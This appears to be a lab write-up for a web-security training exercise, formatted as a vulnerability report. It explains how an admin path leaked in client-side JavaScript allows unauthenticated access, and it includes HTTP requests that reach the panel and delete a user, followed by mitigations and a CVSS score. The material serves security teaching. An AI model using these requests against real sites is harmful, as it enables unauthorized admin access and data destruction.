# Title: Broken Access Control via Unprotected Admin Functionality with Unpredictable URL

## Description
The application hosts administrative functionality at an unpredictable (non-guessable) URL and performs no server-side authorization on it. While the URL is not easily brute-forced, it is **leaked in the client-side JavaScript** served to all users. By inspecting the page source, any unauthenticated user can recover the secret admin path and access privileged functionality, because the only "protection" is the secrecy of the URL.

## Steps to Exploit
1. Browse the application and view the HTML/JavaScript source of a page (e.g., the home page).
2. Locate the script block that conditionally builds the admin link; it contains the hard-coded admin path (e.g., `/admin-abc123`).
3. Browse directly to the disclosed admin URL.
4. Observe the admin panel loads without authentication.
5. Delete the user `carlos`.

## Proof of Concept

**Leaked path in client-side JavaScript:**
```html
<script>
  var isAdmin = false;
  if (isAdmin) {
     var topLinksTag = document.getElementsByClassName("top-links")[0];
     var adminPanelTag = document.createElement('a');
     adminPanelTag.setAttribute('href', '/admin-abc123');  // <-- disclosed path
     adminPanelTag.innerText = 'Admin panel';
     ...
  }
</script>
```

**Direct access (no authentication):**
```
GET /admin-abc123 HTTP/1.1
Host: LAB-ID.web-security-academy.net
```

**Privileged action:**
```
GET /admin-abc123/delete?username=carlos HTTP/1.1
```

The admin path recovered from JavaScript is accessible to an unauthenticated user, and the delete action succeeds — confirming broken access control.

![9201](images/9201.png)
![9202](images/9202.png)
![9203](images/9203.png)

## Impact
- Unauthenticated access to administrative functionality once the URL is recovered.
- Ability to delete users and fully control the application.
- Demonstrates that obscurity is not access control, especially when secrets are shipped to the client.
- Loss of confidentiality, integrity, and availability.

## Mitigation / Remediation
1. Enforce server-side authorization on every admin endpoint, independent of URL secrecy.
2. Never embed sensitive URLs, roles, or logic decisions in client-side code.
3. Apply deny-by-default access control and centralize the logic.
4. Perform role checks on the server, not via client-side `isAdmin` flags.

## CVSS Score
**CVSS v3.1 Score: 9.8 (Critical)**
**Vector:** `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`

### CVSS Justification
- **Attack Vector: Network** — Exploitable remotely via HTTP requests.
- **Attack Complexity: Low** — The URL is plainly visible in page source.
- **Privileges Required: None** — No authentication required.
- **User Interaction: None** — Fully attacker-driven.
- **Scope: Unchanged** — Impact within the application.
- **Confidentiality Impact: High** — Full access to admin data/functions.
- **Integrity Impact: High** — Arbitrary admin actions (e.g., user deletion).
- **Availability Impact: High** — Destructive actions can disrupt service.
